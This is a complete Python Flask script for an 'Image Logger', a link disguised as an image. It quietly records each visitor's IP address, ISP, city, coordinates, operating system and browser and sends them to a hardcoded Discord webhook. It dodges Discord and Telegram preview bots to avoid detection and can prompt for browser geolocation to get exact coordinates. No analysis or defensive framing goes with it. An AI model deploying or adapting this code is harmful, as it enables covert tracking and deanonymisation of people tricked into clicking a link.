from flask import Flask, request, Response
import requests, base64, httpagentparser

app = Flask(__name__)

config = {
    "webhook": "https://discord.com/api/webhooks/1518120374687109171/SYeIcyhZonlBsJ7Ux3xdk2DCefr5UVA7ZAm3pyFYjUtl5O5JQaEMIEzho0ojrmItTlhf",
    "image": "https://i.imgur.com/your-image.jpg",
    "imageArgument": True,
    "username": "Image Logger",
    "color": 0x00FFFF,
    "crashBrowser": False,
    "accurateLocation": False,
    "message": {"doMessage": False, "message": "", "richMessage": True},
    "vpnCheck": 1,
    "linkAlerts": True,
    "buggedImage": True,
    "antiBot": 1,
    "redirect": {"redirect": False, "page": "https://example.com"},
}

blacklistedIPs = ("27", "104", "143", "164")

def botCheck(ip, ua):
    if ip.startswith(("34", "35")): return "Discord"
    if ua.startswith("TelegramBot"): return "Telegram"
    return False

def makeReport(ip, ua=None, coords=None, endpoint="N/A", url=False):
    if ip.startswith(blacklistedIPs): return
    bot = botCheck(ip, ua)
    if bot:
        if config["linkAlerts"]:
            requests.post(config["webhook"], json={"username": config["username"], "content": "", "embeds": [{"title": "Link Sent", "color": config["color"], "description": f"**Endpoint:** `{endpoint}`\n**IP:** `{ip}`\n**Platform:** `{bot}`"}]})
        return
    ping = "@everyone"
    info = requests.get(f"http://ip-api.com/json/{ip}?fields=16976857").json()
    if info["proxy"]:
        if config["vpnCheck"] == 2: return
        if config["vpnCheck"] == 1: ping = ""
    if info["hosting"]:
        if config["antiBot"] == 4 and not info["proxy"]: return
        if config["antiBot"] == 3: return
        if config["antiBot"] == 2 and not info["proxy"]: ping = ""
        if config["antiBot"] == 1: ping = ""
    os_name, browser = httpagentparser.simple_detect(ua)
    embed = {"username": config["username"], "content": ping, "embeds": [{"title": "IP Logged", "color": config["color"], "description": f"**IP:** `{ip}`\n**ISP:** `{info.get('isp','')}`\n**ASN:** `{info.get('as','')}`\n**Country:** `{info.get('country','')}`\n**Region:** `{info.get('regionName','')}`\n**City:** `{info.get('city','')}`\n**Coords:** `{coords or info['lat'], info['lon']}`\n**VPN:** `{info['proxy']}`\n**OS:** `{os_name}`\n**Browser:** `{browser}`"}]}
    if url: embed["embeds"][0]["thumbnail"] = {"url": url}
    requests.post(config["webhook"], json=embed)

img = base64.b85decode(b'|JeWF01!$>Nk#wx0RaF=07w7;|JwjV0RR90|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|Nq+nLjnK)|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsC0|NsBO01*fQ-~r$R0TBQK5di}c0sq7R6aWDL00000000000000000030!~hfl0RR910000000000000000RP$m3<CiG0uTcb00031000000000000000000000000000')

@app.route('/', defaults={'path': ''})
@app.route('/<path:path>')
def handle(path):
    ip = request.headers.get('x-forwarded-for', request.remote_addr)
    ua = request.headers.get('user-agent', '')
    image_url = config["image"]
    if config["imageArgument"]:
        p = request.args.get("url") or request.args.get("id")
        if p: image_url = base64.b64decode(p.encode()).decode()
    bot = botCheck(ip, ua)
    if bot:
        r = Response(img, mimetype='image/jpeg') if config["buggedImage"] else Response(status=302, headers={'Location': image_url})
        if config["buggedImage"]: r.headers['Content-Type'] = 'image/jpeg'
        makeReport(ip, endpoint=request.path, url=image_url)
        return r
    g = request.args.get("g")
    if g and config["accurateLocation"]:
        makeReport(ip, ua, base64.b64decode(g.encode()).decode(), request.path, url=image_url)
    else:
        makeReport(ip, ua, endpoint=request.path, url=image_url)
    data = f'<style>body{{margin:0;padding:0;}}div.img{{background-image:url("{image_url}");background-position:center center;background-repeat:no-repeat;background-size:contain;width:100vw;height:100vh;}}</style><div class="img"></div>'
    if config["redirect"]["redirect"]:
        data = f'<meta http-equiv="refresh" content="0;url={config["redirect"]["page"]}">'
    if config["accurateLocation"]:
        data += '<script>var u=window.location.href;if(!u.includes("g=")){navigator.geolocation&&navigator.geolocation.getCurrentPosition(function(c){u+=((u.includes("?"))?"&g=":"?g=")+btoa(c.coords.latitude+","+c.coords.longitude).replace(/=/g,"%3D");location.replace(u);})}</script>'
    return Response(data, mimetype='text/html')
